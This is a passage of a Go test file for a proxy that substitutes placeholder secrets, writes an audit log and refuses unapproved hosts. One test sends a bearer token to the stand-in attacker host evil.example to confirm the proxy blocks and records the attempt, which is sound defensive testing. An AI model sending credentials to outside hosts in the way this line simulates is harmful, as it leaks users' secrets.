		t.Errorf("loopback: upstream URI = %q", got.URI)
	}
}

func TestProxyPlainHTTPOptIn(t *testing.T) {
	h := newHarness(t)
	h.proxy.opts.PlainHTTPHosts = []string{"plain.example"}
	resp, _ := do(t, h.client(h.caPool), "GET", "http://plain.example/p?k=OC_SECRET_PLAIN_KEY", "", nil)
	if resp.StatusCode != 200 {
		t.Fatal(resp.StatusCode)
	}
	if got := h.recv(); got.URI != "/p?k=plain_PPPPPPPPPPPPPPPPPPPP" {
		t.Errorf("upstream URI = %q", got.URI)
	}
	if row := h.rec.wait(t, 1); row.Outcome != audit.Substituted || row.Host != "plain.example" {
		t.Errorf("row = %+v", row)
	}
}

func TestProxyWithAuditStore(t *testing.T) {
	store, err := audit.Open(filepath.Join(t.TempDir(), "audit.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()
	h := newHarness(t)
	h.proxy.opts.Recorder = store
	c := h.client(h.caPool)
	do(t, c, "GET", "https://api.stripe.example/a", "", map[string]string{"Authorization": "Bearer OC_SECRET_STRIPE_SECRET_KEY"})
	do(t, c, "GET", "https://evil.example/b", "", map[string]string{"Authorization": "Bearer OC_SECRET_STRIPE_SECRET_KEY"})
	h.recv()
	ctx := context.Background()
	var rows []audit.Row
	for i := 0; i < 200 && len(rows) < 2; i++ {
		rows, _ = store.Query(ctx, audit.Filter{})
		time.Sleep(5 * time.Millisecond)
	}
	if len(rows) != 2 || rows[0].Path != "/b" || rows[1].Path != "/a" {
		t.Fatalf("rows = %+v", rows)
	}
	refused, _ := store.Query(ctx, audit.Filter{Refused: true})
	if len(refused) != 1 || refused[0].Host != "evil.example" {
		t.Errorf("refused = %+v", refused)
	}
	if n, err := store.Verify(ctx); err != nil || n != 2 {
		t.Errorf("Verify = %d %v", n, err)
	}
}

func TestProxyStartFailsOnBusyPort(t *testing.T) {
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	state := t.TempDir()
	p, err := New(Options{ListenAddr: ln.Addr().String(),
		CAKeyFile: filepath.Join(state, "ca.key"), CACertFile: filepath.Join(state, "ca.pem"), CABundleFile: filepath.Join(state, "b.pem")})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := p.Start(); err == nil {
		t.Fatal("Start succeeded on a busy port")
	}
}
